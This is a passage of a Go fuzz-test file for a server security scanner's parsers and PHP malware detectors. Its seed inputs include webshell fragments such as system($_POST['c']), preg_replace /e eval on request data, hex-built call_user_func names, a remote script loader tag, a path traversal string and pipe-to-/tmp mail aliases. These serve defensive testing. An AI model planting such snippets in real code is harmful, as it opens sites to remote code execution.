package checks

import (
	"encoding/hex"
	"fmt"
	"net/netip"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode"
	"unicode/utf8"

	"github.com/pidginhost/csm/internal/admission"
	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/config"
)

func FuzzOmitJailReferences(f *testing.F) {
	withJailMountRoots(f, "/home/virtfs")
	f.Add("File: /home/alice/site.php")
	f.Add("See (/home/virtfs/bob/home/alice/) and /home/virtfs-extra/")
	f.Fuzz(func(t *testing.T, prefix string) {
		before, _ := omitJailReferences(prefix)
		got, omitted := omitJailReferences(prefix + " /home/virtfs/bob/home/alice/site.php /home/carol/site.php")
		if !omitted || got != before+"  /home/carol/site.php" {
			t.Fatalf("unexpected handling of jail path after %q", prefix)
		}
	})
}

func FuzzCountWPLoopback(f *testing.F) {
	for _, uri := range []string{
		"/wp-cron.php?doing_wp_cron=123.456",
		"/ajax?action=sync&nonce=123",
		"/ajax?action=" + strings.Repeat("a", 5000),
		"/ajax?action=a\x1bb\x00c\x7fd\xff",
		"/ajax?action=a%0AFAKE%20LINE",
	} {
		f.Add(wpLoopbackLine{ip: "127.0.0.1", at: wpLoopbackHour(12), method: "POST", uri: uri, status: 500, ua: wpLoopbackTestUA}.String())
	}
	f.Add(wpLoopbackLine{ip: "::1", at: wpLoopbackHour(13), method: "POST", uri: "/wp-cron.php", status: 599, ua: "WordPress/7.0;\x1b\xff"}.String())
	f.Add("")
	f.Fuzz(func(t *testing.T, line string) {
		if len(line) > wpLoopbackMaxLineBytes {
			return
		}
		jobs := make(map[string]*wpLoopbackJob)
		if !countWPLoopback(jobs, line, wpLoopbackHour(12)) {
			t.Fatal("one record exhausted the job budget")
		}
		if len(jobs) > 1 {
			t.Fatalf("one record produced %d jobs", len(jobs))
		}
		for _, job := range jobs {
			requests, serverKO := 0, 0
			for _, c := range job.Hours {
				requests, serverKO = requests+c[0], serverKO+c[1]
			}
			if requests != 1 || serverKO < 0 || serverKO > 1 {
				t.Fatalf("invalid counts: %+v", job)
			}
			for text, limit := range map[string]int{job.Target: wpLoopbackMaxTargetLen, job.UA: 512} {
				if len(text) > limit || !utf8.ValidString(text) || strings.ContainsFunc(text, unicode.IsControl) {
					t.Errorf("unsafe display field: %q", text)
				}
			}
		}
	})
}

func FuzzParsePluginNoticeRow(f *testing.F) {
	f.Add("litespeed.admin_display.messages\t0\tx")
	f.Add(pluginNoticeQueryRow("litespeed.cdn_setup._summary", "<script\nsrc=https://loader.example.com/x.js></script>"))
	f.Add("litespeed.admin_display.msg_pin\t1\tx0g")
	f.Add("litespeed.admin_display.messages\t65537\tx")
	f.Fuzz(func(t *testing.T, line string) {
		option, value, complete := parsePluginNoticeRow(line)
		if !complete {
			if option != "" || value != "" {
				t.Fatal("incomplete row exposed partial option data")
			}
			return
		}
		parts := strings.SplitN(line, "\t", 3)
		size, err := strconv.ParseInt(parts[1], 10, 64)
		if err != nil || int64(len(value)) != size || len(value) > maxPluginNoticeBytes {
			t.Fatal("complete row has missing or excessive bytes")
		}
		if option != parts[0] || !strings.EqualFold("x"+hex.EncodeToString([]byte(value)), parts[2]) {
			t.Fatal("complete row changed stored bytes")
		}
	})
}

// These are fuzz targets for the string parsers that accept external input
// (log lines, finding messages, wp-config bodies, /proc/net/tcp rows).
// Most targets assert that the function returns without panicking on any input.
// Parsers whose output crosses a boundary also assert shape invariants.
//
// Run the seed corpus with `go test -run=Fuzz`. Run actual fuzzing with
// `go test -fuzz=FuzzFoo -fuzztime=30s ./internal/checks/` during
// investigation.

func FuzzPHPTerminatesImmediately(f *testing.F) {
	for _, seed := range []string{
		"",
		"<?php exit('Access denied'); __halt_compiler(); ?>",
		"<?php\vexit(); ?><?php echo 1;",
		`<?php exit("{${print('EXECUTED')}}");`,
		`<?php exit('a' . print('EXECUTED'));`,
		"<?php exit(<<<X\ndata\nX\n);",
		"<?php // guard\nexit();",
		"<?php __halt_compiler();",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, body string) {
		if !PHPTerminatesImmediately([]byte(body)) {
			return
		}
		if !IsBenignPHPStubBytesComplete([]byte(body), false) {
			t.Fatal("immediate terminator rejected by the shared stub parser")
		}
		if !PHPTerminatesImmediately([]byte(body + "<?php echo 1;")) {
			t.Fatal("an accepted partial terminator depended on the unseen suffix")
		}
		for _, space := range []string{"\v", "\f"} {
			invalidTag := strings.Replace(body, "<?php", "<?php"+space, 1)
			if PHPTerminatesImmediately([]byte(invalidTag)) {
				t.Fatal("an invalid opening tag was accepted")
			}
		}
	})
}

func FuzzWPVersionData(f *testing.F) {
	for _, seed := range []string{
		"", "<?php $wp_version = '7.1';",
		"<?php $wp_version = '7.1'; $required_php_extensions = ['json'];",
		"<?php $wp_version = phpversion();",
		"<?php $wp_version = '7.1'; #[Example] function example() {} print(123);",
		"<?php $wp_version = '7.1'; /* unterminated",
		"<?php $wp_version = '7.1'; // comment\rprint('EXECUTED');",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, body string) {
		if IsWPVersionDataBytesComplete([]byte(body), false) {
			t.Fatal("incomplete version data accepted")
		}
		if IsWPVersionDataBytesComplete([]byte(body), true) {
			for _, suffix := range []string{
				"\n/**/system($_POST['c']);",
				// The leading "/**/" also closes a comment the body left open.
				"\n/**/// comment\rsystem($_POST['c']);",
				"\n/**/# comment\rsystem($_POST['c']);",
			} {
				if IsWPVersionDataBytesComplete([]byte(body+suffix), true) {
					t.Fatalf("executable suffix %q accepted as version data", suffix)
				}
			}
		}
	})
}

func FuzzArchiveEntrySignalsSiteBackup(f *testing.F) {
	f.Add("mysite-2024-01-01/wp-config.php")
	f.Add("site/sites/default/settings.php")
	f.Add("../wp-config.php")
	f.Add(`C:\public_html\index.php`)
	f.Add("some-plugin/settings.php")
	f.Add("Site/configuration.php")
	f.Add("Site/includes/defines.php")
	f.Add(" site/administrator/index.php")
	f.Add("")
	f.Fuzz(func(t *testing.T, name string) {
		_ = archiveEntrySignalsSiteBackup(name)
		_, _ = archiveNestedJoomlaConfigDir(name)
		_, _ = archiveJoomlaRuntimeDir(name)
		for _, unsafe := range []string{"../" + name, "/" + name, `C:\` + name} {
			if archiveEntrySignalsSiteBackup(unsafe) {
				t.Fatalf("unsafe archive path %q was classified", unsafe)
			}
			if _, ok := archiveNestedJoomlaConfigDir(unsafe); ok {
				t.Fatalf("unsafe archive path %q was paired as Joomla config", unsafe)
			}
			if _, ok := archiveJoomlaRuntimeDir(unsafe); ok {
				t.Fatalf("unsafe archive path %q was paired as Joomla runtime", unsafe)
			}
		}
	})
}

func FuzzIsSampleSQLPath(f *testing.F) {
	f.Add("/ajaxCRUD/examples/example.sql")
	f.Add("/crud-php-simple-master/database.sql")
	f.Add("/examples/customer.sql")
	f.Add("/testdata/rows.sql.gz")
	f.Add("")
	f.Fuzz(func(t *testing.T, rel string) {
		got := isSampleSQLPath(rel)
		if got != isSampleSQLPath(rel) {
			t.Fatalf("isSampleSQLPath(%q) is non-deterministic", rel)
		}
		if got && !strings.HasSuffix(strings.ToLower(rel), ".sql") {
			t.Fatalf("isSampleSQLPath(%q) accepted a non-SQL path", rel)
		}
	})
}

// Plugin versions come from attacker-influenceable plugin metadata. Invalid
// and oversized components must stay non-matching without panicking.
func FuzzVersionLess(f *testing.F) {
	seeds := []string{"", "1", "1.2.3", "2.6.7", "9999999999999999999.0", "a.b.c", "1.2.3-beta", "..", "1.-1"}
	for _, a := range seeds {
		for _, b := range seeds {
			f.Add(a, b)
		}
	}
	f.Fuzz(func(t *testing.T, a, b string) {
		lt := versionLess(a, b)
		gt := versionLess(b, a)
		if lt && gt {
			t.Fatalf("versionLess is inconsistent for %q,%q (both directions true)", a, b)
		}
		_ = matchPluginVuln(a, pluginVuln{FixedIn: b, MinAffected: a})
	})
}

func FuzzExtractIPAfterKeyword(f *testing.F) {
	// Seeds cover the shapes the function sees in real logs.
	f.Add("Accepted publickey for root from 203.0.113.5 port 22", "from")
	f.Add("rip=198.51.100.99, lip=10.0.0.1", "rip=")
	f.Add("", "")
	f.Add("keyword at the end keyword=", "keyword=")
	f.Add("ipv6 from 2001:db8::1 port 22", "from")
	f.Fuzz(func(t *testing.T, line, keyword string) {
		if ip := extractIPAfterKeyword(line, keyword); ip != "" {
			if _, err := netip.ParseAddr(ip); err != nil || !strings.Contains(line, keyword) {
				t.Fatalf("address %q without a matching field", ip)
			}
		}
	})
}

// A recording's message is attacker-influenced text. Whatever it holds, the
// recovered address is canonical, never loopback or unspecified, and the
// live extractor reads nothing from the message.
func FuzzRecordedSourceIP(f *testing.F) {
	f.Add("SMTP brute force from 203.0.113.5: 5 failed auths in 10m0s")
	f.Add("WordPress brute force from [2001:db8::5]:443")
	f.Add("injected from 198.51.100.7 from 127.0.0.1")
	f.Add("")
	f.Fuzz(func(t *testing.T, msg string) {
		got := RecordedSourceIP(alert.Finding{Message: msg})
		if got != "" {
			addr, err := netip.ParseAddr(got)
			if err != nil || addr.String() != got || addr.IsLoopback() || addr.IsUnspecified() {
				t.Fatalf("RecordedSourceIP(%q) = %q, not a canonical routable address", msg, got)
			}
		}
		if live := extractIPFromFinding(alert.Finding{Message: msg}); live != "" {
			t.Fatalf("live extraction read %q from message %q", live, msg)
		}
	})
}

// The peer log is written by the web server, but its lines pass through a
// file any root process can append to. Whatever a line holds, a parsed
// address is valid, zoneless and unmapped.
func FuzzParseWebPeerLine(f *testing.F) {
	f.Add("1795204579 site.example 203.0.113.5 203.0.113.5")
	f.Add("1795204579 site.example [2001:db8::5]:443 2001:db8::5")
	f.Add("1795204579 site.example ::ffff:192.0.2.7 192.0.2.7")
	f.Add("")
	f.Fuzz(func(t *testing.T, line string) {
		_, _, peer, client, ok := ParseWebPeerLine(line)
		if !ok {
			return
		}
		for _, a := range []netip.Addr{peer, client} {
			if !a.IsValid() || a.Zone() != "" || a.Is4In6() {
				t.Fatalf("ParseWebPeerLine(%q) returned %v", line, a)
			}
		}
	})
}

func FuzzFTPPeerPosition(f *testing.F) {
	for _, user := range []string{"alice", "x 198.51.100.7 y", "x (a@198.51.100.7) y", "", ") (?@2001:db8::7)"} {
		f.Add(user)
	}
	f.Fuzz(func(t *testing.T, user string) {
		for peer, want := range map[string]string{
			"(?@203.0.113.5)":    "203.0.113.5",
			"(?@2001:db8::5)":    "2001:db8::5",
			"(?@client.example)": "",
			"(unknown)":          "",
			"":                   "",
		} {
			for _, prefix := range []string{"", "2026-11-01T12:00:00Z ", "2026-11-01T12:00:00Z host "} {
				line := prefix + "pure-ftpd: " + peer + " [WARNING] Authentication failed for user [" + user + "]"
				if got := PureFTPDClientIP(line); got != want {
					t.Fatalf("prefix %q, peer %q, user %q: got %q, want %q", prefix, peer, user, got, want)
				}
			}
		}
	})
}

func FuzzFTPLoginAccount(f *testing.F) {
	// The username is attacker-chosen and appears verbatim in pure-ftpd logs.
	f.Add("Jun 21 20:00:25 host pure-ftpd[1]: (?@203.0.113.5) [INFO] backup is now logged in")
	f.Add("host pure-ftpd[1]: (?@127.0.0.1) [INFO] __cpanel__service__auth__ftpd__X is now logged in")
	f.Add("host pure-ftpd[1]: (u@1.2.3.4) [INFO] user@domain.tld is now logged in")
	f.Add(" is now logged in")
	f.Add("is now logged in")
	f.Add("no marker")
	f.Add("")
	f.Fuzz(func(t *testing.T, line string) {
		got := FTPLoginAccount(line)
		// The account must be a substring of the input and never contain the marker.
		if got != "" && !strings.Contains(line, got) {
			t.Fatalf("account %q not present in input %q", got, line)
		}
		if strings.Contains(got, " is now logged in") {
			t.Fatalf("account %q leaked the marker", got)
		}
	})
}

func FuzzFTPLoginFinding(f *testing.F) {
	f.Add("2026-11-01T12:00:00Z pure-ftpd[1]: (alice@203.0.113.5) [INFO] alice is now logged in")
	f.Add("Nov  5 09:00:00 host pure-ftpd[1]: (?@203.0.113.5) [INFO] alice is now logged in")
	f.Add("pure-ftpd: (?@2001:db8::1) [WARNING] Authentication failed for user [x is now logged in]")
	f.Add("pure-ftpd: (?@203.0.113.5) [DEBUG] Command [USER] [x is now logged in]")
	f.Add("")
	f.Fuzz(func(t *testing.T, line string) {
		finding, ok := FTPLoginFinding(line, nil)
		if !ok {
			return
		}
		if FTPLoginAccount(line) == "" || finding.SourceIP == "" || finding.Check != "ftp_login" {
			t.Fatalf("accepted incomplete login: %+v", finding)
		}
		if len(line) <= ftpLoginDetailsBytes && finding.Details != line {
			t.Fatal("lost the authenticated account record")
		}
		if len(finding.Details) > ftpLoginDetailsBytes+len("...") {
			t.Fatalf("details hold %d bytes", len(finding.Details))
		}
		if account := FTPLoginAccount(line); len(account) <= ftpLoginDetailsBytes && finding.LoginAccount != account {
			t.Fatal("lost the authenticated login name")
		}
		if len(finding.LoginAccount) > ftpLoginDetailsBytes+len("...") {
			t.Fatalf("login name holds %d bytes", len(finding.LoginAccount))
		}
	})
}

func FuzzSplitValiasDests(f *testing.F) {
	for _, seed := range []string{
		`local@example.test,"|/usr/bin/handler --arg=a,b"`,
		`"unterminated,attacker@external.test,|/tmp/run`,
		`'quoted@example.test',plain@example.test`,
		`"|\"/usr/local/cpanel/bin/autorespond\" \"a,b\"", "|/home/bob/relay"`,
		"",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, input string) {
		_ = slices.Collect(SplitValiasDests(input))
		// A quoted command can contain commas and escaped quotes without
		// inventing destinations or absorbing the next forwarder.
		command := "|/home/bob/" + input + "/relay"
		escaped := strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(command)
		got := slices.Collect(SplitValiasDests(`"` + escaped + `", second@example.test`))
		if len(got) != 2 || got[0] != command || got[1] != "second@example.test" {
			t.Fatalf("quoted pipe did not round-trip: input=%q destinations=%q", command, got)
		}
	})
}

func FuzzFirstPipeCommandWord(f *testing.F) {
	for _, seed := range []string{
		"/usr/local/cpanel/bin/autorespond bob@example.test",
		`"\x2fusr/local/cpanel/bin/autorespond"`,
		`"\57usr/local/cpanel/bin/autorespond"`,
		`"\0\x\777\b\f\n\r\t\v\"\\"`,
		`/usr/local/cpanel/bin/auto'respond'`,
		"\u00a0/usr/local/cpanel/bin/autorespond",
		"|\x00",
		"",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, input string) {
		word := firstPipeCommandWord(input)
		if strings.IndexByte(word, 0) >= 0 {
			t.Fatalf("command word contains NUL: %q", word)
		}
		// A non-ASCII byte before an absolute path makes it a different,
		// relative executable; it cannot identify a cPanel built-in.
		if isSafePipe("|\u00a0" + input) {
			t.Fatalf("relative executable treated as a built-in: %q", input)
		}
	})
}

func FuzzParseValiasEntries(f *testing.F) {
	for _, seed := range []string{
		"bob@example.test: \"|/usr/local/cpanel/bin/autorespond bob@example.test /home/bob/.autorespond\"\n",
		"list-admin@example.test: \"|/usr/local/cpanel/3rdparty/mailman/mail/wrapper mailowner list_example.test\"\n",
		"*: :fail: No Such User Here\n# comment\nplain: a@example.test, \"|/tmp/run --to a,b\"\n",
		"@: x\nbob@: y\n",
		"bob@example.test:\n \"|/tmp/run\"\n# c\n x@example.test\n",
		"\"b\\x6fb\" \"|/tmp/run\"\x00\n.sh\n",
		"# list\nx@y.example, \"a\n:include:/x\n:fail: x\n",
		"",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, input string) {
		entries, _ := ParseValiasEntries(strings.NewReader(input), "example.test")
		for _, e := range entries {
			if e.LocalPart == "" || e.Domain == "" || e.Dest == "" {
				t.Fatalf("entry with empty field: %+v", e)
			}
		}
		first := ""
		parseIncludedList("evil@drop.example\n"+input, func(dest string) bool {
			if dest == "" {
				t.Fatal("empty destination")
			}
			if first == "" {
				first = dest
			}
			return true
		})
		if first != "evil@drop.example" {
			t.Fatalf("first destination = %q", first)
		}
	})
}

func FuzzFirstField(f *testing.F) {
	f.Add("203.0.113.5 - - [14/Apr/2026:10:00:00 +0000] \"GET /\"")
	f.Add("2001:db8::1 rest of line")
	f.Add("not-an-ip first field here")
	f.Add("")
	f.Add("   ")
	f.Fuzz(func(t *testing.T, line string) {
		_ = firstField(line)
	})
}

func FuzzExtractPID(f *testing.F) {
	f.Add("PID: 12345, exe=/bin/ls")
	f.Add("info before PID: 999 trailing")
	f.Add("PID: 42")
	f.Add("PID: 7\nlater")
	f.Add("no pid here")
	f.Add("PID: ")
	f.Fuzz(func(t *testing.T, details string) {
		if pid := extractPID(details); pid != "" && (!strings.Contains(details, pid) || strings.ContainsAny(pid, " ,\t\n")) {
			t.Fatalf("invalid PID field %q", pid)
		}
	})
}

func FuzzExtractFilePath(f *testing.F) {
	f.Add("webshell at /home/u/public_html/x.php was found")
	f.Add("file in /dev/shm/y.so")
	f.Add("comma terminator: /home/a/b.php, more")
	f.Add("no path mentioned")
	f.Add("")
	f.Add("/home/")
	f.Add("/var/tmp/")
	f.Fuzz(func(t *testing.T, message string) {
		if path := extractFilePath(message); path != "" && (!filepath.IsAbs(path) || !strings.Contains(message, path) || strings.ContainsAny(path, " ,\n")) {
			t.Fatalf("invalid path %q", path)
		}
	})
}

func FuzzFilesMatchSelectsByName(f *testing.F) {
	for _, pattern := range []string{
		`\.php$`,
		`^(?:\.php|logo)$`,
		`^(?:foo\|bar|[a|b]+)\.(?:php|phtml)$`,
		`^logo(?:\.php)?$`,
		`(?i:foo)\.php`,
		`[unterminated`,
		`(unterminated`,
		`\\`,
		"",
	} {
		f.Add(pattern)
	}
	f.Fuzz(func(t *testing.T, pattern string) {
		if filesMatchSelectsByName(pattern) {
			return
		}
		re, err := regexp.Compile(pattern)
		if err != nil {
			return
		}
		for _, name := range []string{"", "logo", "index", "php", "foo", "a|b", "filename"} {
			if re.MatchString(name) {
				t.Fatalf("pattern %q matches dotless filename %q but was classified extension-only", pattern, name)
			}
		}
	})
}

func FuzzExtractEximMsgID(f *testing.F) {
	f.Add("phishing detected (message: 2jKPFm-000abc-1X) blah")
	f.Add("no marker")
	f.Add("(message: open-but-no-close")
	f.Add("(message: )")
	f.Add("(message: ../../etc/passwd)")
	f.Add(`"name (message: 1vOutB-000002-CD) pass='"@example.com`)
	f.Fuzz(func(t *testing.T, message string) {
		const msgID = "1vOutA-000001-AB"
		finding := "Suspicious outbound email from " + message + " (message: " + msgID + ")"
		if got := extractEximMsgID(finding); got != msgID {
			t.Fatalf("sender text changed message ID to %q, want %q", got, msgID)
		}
		saved := alert.SanitizeFinding(alert.Finding{Message: finding})
		if got := extractEximMsgID(saved.Message); got != "" && got != msgID {
			t.Fatalf("redacted sender text changed message ID to %q, want empty or %q", got, msgID)
		}
	})
}

func FuzzExtractPHPDefine(f *testing.F) {
	f.Add("define( 'DB_NAME', 'mydb' );")
	f.Add("define(\"DB_USER\", \"root\");")
	f.Add("define('DISABLE_WP_CRON', true);")
	f.Add("define('WP_MEMORY_LIMIT', 256);")
	f.Add("// commented out")
	f.Add("")
	f.Add("define(")
	f.Add("define(,,,,)")
	f.Fuzz(func(t *testing.T, line string) {
		if value := extractPHPDefine(line); !strings.Contains(line, value) {
			t.Fatal("value absent from input")
		}
		if got := extractPHPDefine("define('X', '" + line + "');"); got != line {
			t.Fatal("quoted value changed")
		}
	})
}

func FuzzPHPIniSecurityDirectives(f *testing.F) {
	f.Add("disable_functions = bypassed by 0xnix\n")
	f.Add("allow_url_include = yes ; enabled\nopen_basedir = /srv/www:/\n")
	f.Add("disable_functions_backup = none\n; allow_url_include = on\n")
	f.Add(`disable_functions = "exec,system"`)
	f.Add("")
	f.Fuzz(func(t *testing.T, content string) {
		bypass := PHPConfigSecurityBypasses(content)
		if len(bypass) > 3 {
			t.Fatalf("PHPConfigSecurityBypasses returned %d findings", len(bypass))
		}
		full := analyzePHPINI(content)
		if len(full) > len(dangerousPHPFunctions)+3 {
			t.Fatalf("analyzePHPINI returned %d findings", len(full))
		}
	})
}

func FuzzPHPAuditINI(f *testing.F) {
	f.Add("session.upload_progress.enabled = Off\n", false)
	f.Add("[HOST=one.example]\nsession.upload_progress.enabled = 0|1\n", false)
	f.Add("[www]\nphp_admin_flag[session.upload_progress.enabled] = On\n", true)
	f.Add("[www]\nphp_admin_flag[fatal_error_backtraces] = On\n", true)
	f.Add("[www]\nphp_value [ \"fatal_error_backtraces\" ] = On\n", true)
	f.Add("[www]\nphp_admin_flag[fatal_error_backtraces] = On\nphp_admin_value[fatal_error_backtraces] = Off\n", true)
	f.Add("value = \"multiline\nsession.upload_progress.enabled = Off\n\"\n", false)
	f.Fuzz(func(t *testing.T, content string, pools bool) {
		settings := phpAuditINI{"": {}}
		poolSettings := phpAuditINI{}
		parsed := settings
		if pools {
			parsed = poolSettings
			settings[""][phpUploadProgressKey] = "Off"
			settings[""][phpFatalErrorBacktracesKey] = "Off"
		}
		parsed.merge(content, pools)
		if len(parsed) > strings.Count(content, "\n")+2 {
			t.Fatal("more scopes than input lines")
		}
		for _, key := range []string{phpUploadProgressKey, phpFatalErrorBacktracesKey} {
			if settings.settingDisabled(key, poolSettings) {
				value, set := settings[""][key]
				if !set || !phpAuditBoolDisabled(value) {
					t.Fatal("reported disabled without an explicit global off setting")
				}
			}
			// A conditional off never disables the default global setting.
			delete(settings[""], key)
			if settings.settingDisabled(key, poolSettings) {
				t.Fatal("conditional settings disabled the global default")
			}
		}
	})
}

func FuzzHasPregReplaceEvalWithRequest(f *testing.F) {
	f.Add("preg_replace('/.*/e', $_POST['c'], $s);")
	f.Add("preg_replace('~x~ie', $r, $s);")
	f.Add("preg_replace('/[a-z]+/i', 'x', $s);")
	f.Add("$doc = \"preg_replace('/a/e', ...)\";")
	f.Add(`preg_replace('!s:(\d+):"(.*?)";!e', "'s:'.strlen('$2')", $serial);`)
	f.Add("preg_replace('/x/e', $r, $_GET['s']);")
	f.Add("$x = $_POST['c']; preg_replace('/x/e', $x, $s);")
	f.Add(`preg_replace("/$_GET[p]/e", "'ok'", $subject);`)
	f.Add("function f() { $x = $_POST['c']; } preg_replace('/x/e', $x, $s);")
	f.Add("preg_replace(")
	f.Add("preg_replace('")
	f.Add("preg_replace('/')")
	f.Add("preg_replace('(unterminated")
	f.Add("preg_replace ( '{x}e' ,")
	f.Add("")
	f.Add("preg_replace")
	f.Fuzz(func(t *testing.T, s string) {
		_ = phpExpressionsIn(s).hasPregReplaceEvalWithRequest()
	})
}

func FuzzHasCallUserFuncHexNameBuild(f *testing.F) {
	f.Add("call_user_func(\"\\x73\".\"\\x79\".\"\\x73\", $a);")
	f.Add("$n = \"\\x63\".\"\\x75\".\"\\x72\"; call_user_func($n, $x);")
	f.Add("$n = \"\\x63\"; $n .= \"\\x75\"; $n .= \"\\x72\"; call_user_func($n, $x);")
	f.Add("call_user_func_array($cb, $args);")
	f.Add("call_user_func(")
	f.Add("$n = ; call_user_func($n);")
	f.Add("call_user_func($")
	f.Add("$ .= ")
	f.Add("")
	f.Fuzz(func(t *testing.T, s string) {
		_ = phpExpressionsIn(stripPHPCommentsFromCode(s)).hasCallUserFuncHexNameBuild()
	})
}

func FuzzStripPHPHeredoc(f *testing.F) {
	// Heredoc/nowdoc openers and bodies the strip functions must walk without
	// panicking or running off the end of the buffer.
	f.Add("$a = <<<EOT\nbody line\nEOT;\n$b = 1;\n")
	f.Add("$a = <<<'EOT'\nsystem($_GET[c]);\nEOT;\n")
	f.Add("$a = <<<\"EOT\"\n  indented\n  EOT;\n")
	f.Add("<<<EOT") // opener, no body, no close
	f.Add("<<<")    // bare marker
	f.Add("<<<EOT\nunterminated body with 'quote and \"quote")
	f.Add("$x = <<<EOT\nEOT") // close at EOF, no newline after label
	f.Add("a << b < c <<< d") // not a heredoc
	f.Add("<<<123\nx\n123\n") // label not an identifier
	f.Fuzz(func(t *testing.T, code string) {
		// Neither pass may panic, and the comment pass must preserve length-ish
		// invariants only loosely; we only assert no crash here.
		_ = stripPHPCommentsFromCode(code)
		_ = stripPHPStringsFromCode(code)
		// The opener/end helpers must also be panic-free on arbitrary offsets.
		for i := 0; i < len(code); i++ {
			if label, bodyStart, ok := phpHeredocOpen(code, i); ok {
				_ = phpHeredocEnd(code, bodyStart, label)
			}
		}
	})
}

func FuzzPHPCodeOnly(f *testing.F) {
	// Mixed PHP/HTML shapes the inline-HTML blanker must walk without panicking.
	f.Add("<?php echo 1; ?>\n<p>html</p>\n<?php system($_GET['c']); ?>")
	f.Add("<p>don't desync me</p><?php $x = `id`; ?>")
	f.Add("<?= $_SERVER['HTTP_HOST'] ?>")
	f.Add("<?php $s = \"a ?> b\"; echo $s; ?>")         // ?> inside a string
	f.Add("<?php /* ?> */ echo 1; ?>")                  // ?> inside a block comment
	f.Add("<?php // trailing ?> html <?php echo 2; ?>") // ?> ends a line comment
	f.Add("<?php $h = <<<EOT\n?> not a tag\nEOT;\n?>")  // ?> inside a heredoc
	f.Add("<?php #[Example('?>')] function example() {} system($_GET['c']);")
	f.Add("<?php # comment\r#[Example(<<<'TEXT'\n?>\nTEXT)] function example() {}")
	f.Add("plain html with no php tags at all")
	f.Add("<?")
	f.Add("<?php")
	f.Add("")
	f.Fuzz(func(t *testing.T, code string) {
		out := phpCodeOnly(code)
		// The blanker substitutes byte-for-byte (HTML->space, <?php->spaces,
		// ?>-> "; "), so output length must equal input length. A drift means
		// an off-by-one that could swallow or duplicate code bytes.
		if len(out) != len(code) {
			t.Fatalf("length changed: in=%d out=%d", len(code), len(out))
		}
	})
}

func FuzzCanonicalSuperglobalAliases(f *testing.F) {
	for _, code := range []string{
		`${'_POST'}['x']`,
		"$GLOBALS[/*\r\n*/'_GET']",
		`'${"_POST"}'; "\${'_GET'}";`,
		`"{${'_POST'}["x"]}"`,
		"<<<'TEXT'\n${'_POST'}\nTEXT;",
		"<<<TEXT\n{${'_POST'}['x']}\nTEXT;",
		`${/* first */ '_SAFE' . /* second */ '_POST'}`,
	} {
		f.Add(code)
	}
	f.Fuzz(func(t *testing.T, code string) {
		out := canonicalSuperglobalAliases(code)
		if len(out) != len(code) {
			t.Fatalf("length changed: %d to %d", len(code), len(out))
		}
		for i := range code {
			if (code[i] == '\n' || code[i] == '\r') && out[i] != code[i] {
				t.Fatalf("line break moved at %d", i)
			}
		}
		if again := canonicalSuperglobalAliases(out); again != out {
			t.Fatal("normalization is not idempotent")
		}
	})
}

func FuzzCloakOptionParsers(f *testing.F) {
	f.Add("YTowOnt9")
	f.Add(`a:1:{s:14:"sitemap7\.xml$";s:26:"index.php?feed=xmlsitemap7";}`)
	f.Add("a:1:{\x00")
	f.Add("")
	f.Fuzz(func(t *testing.T, input string) {
		decoded, decodedOK := decodeBase64Payload(input)
		if decodedOK {
			if len(input) > maxCloakOptionBytes || len(decoded) > maxCloakOptionBytes {
				t.Fatalf("base64 decoder exceeded its byte bound: input=%d decoded=%d", len(input), len(decoded))
			}
			_ = isPHPSerializedArray(decoded)
		}

		routes, complete := doorwaySitemapRoutesChecked(input)
		if !complete && len(routes) != 0 {
			t.Fatalf("incomplete rewrite rules returned routes: %v", routes)
		}
		for _, route := range routes {
			if route == "" || len(route) > 10 || len(route) > 1 && route[0] == '0' {
				t.Fatalf("non-canonical route number returned: %q", route)
			}
			for _, digit := range route {
				if digit < '0' || digit > '9' {
					t.Fatalf("non-numeric route number returned: %q", route)
				}
			}
		}

		_, _, _ = parseCloakOptionRow(input)
	})
}

func FuzzStoredCloakComponents(f *testing.F) {
	f.Add([]byte(`define('DONOTCACHEPAGE', true); $_SERVER['HTTP_USER_AGENT']; 'Googlebot';`))
	f.Add([]byte(`$cache = false; define('WP_CACHE', $cache); str_rot13('Tbbtyrobg');`))
	f.Add([]byte(`/* unclosed comment define('DONOTCACHEPAGE', true)`))
	f.Add([]byte{})
	f.Fuzz(func(t *testing.T, code []byte) {
		if len(code) > maxStoredCodeBytes {
			return
		}
		cache, crawler := storedCloakComponents(code)
		if len(cache) > maxStoredCloakDetailNames || len(crawler) > maxStoredCloakDetailNames {
			t.Fatalf("component bounds exceeded: cache=%d crawler=%d", len(cache), len(crawler))
		}
		if note := storedCloakNote(cache, crawler); len(note) > 1024 {
			t.Fatalf("cloak note exceeded detail bound: %d bytes", len(note))
		}
	})
}

func FuzzParseSessionTokenIPs(f *testing.F) {
	f.Add(`a:1:{s:5:"token";a:4:{s:10:"expiration";i:1775817506;s:2:"ip";s:11:"203.0.113.7";s:2:"ua";s:11:"Mozilla/5.0";s:5:"login";i:1775644706;}}`)
	f.Add(`a:1:{s:2:"ip";s:1:"203.0.113.7";}`)
	f.Add(`s:2:"ip";s:11:"203.0.113.7";`)
	f.Add("")
	f.Fuzz(func(t *testing.T, serialized string) {
		for _, ip := range parseSessionTokenIPs(serialized) {
			addr, err := netip.ParseAddr(ip)
			if err != nil || addr.Unmap().String() != ip {
				t.Fatalf("parseSessionTokenIPs returned a non-canonical IP: %q", ip)
			}
		}
	})
}

func FuzzParseHexAddr(f *testing.F) {
	// /proc/net/tcp column 1 / 2 format: hex_ip:hex_port
	f.Add("01010101:0035")
	f.Add("0100007F:ABCD")
	f.Add("00000000:0000")
	f.Add("")
	f.Add(":")
	f.Add("zzzz:zzzz")
	f.Add("0123456789ABCDEF01234567:0050") // IPv6-ish
	f.Fuzz(func(t *testing.T, s string) {
		_, _ = parseHexAddr(s)
	})
}

func FuzzDecodeHexString(f *testing.F) {
	f.Add("")
	f.Add("6c73") // "ls"
	f.Add("odd-length-not-hex")
	f.Add("g0ff") // non-hex char
	f.Add("0000") // all zeros
	f.Fuzz(func(t *testing.T, s string) {
		_ = decodeHexString(s)
	})
}

func FuzzScanAuditWrites(f *testing.F) {
	f.Add(`type=SYSCALL msg=audit(1.0:1): success=yes auid=0 uid=0 comm="x" exe="/x" key="csm_crond_change"` + "\n" +
		`type=PATH msg=audit(1.0:1): item=0 name="a" nametype=CREATE`)
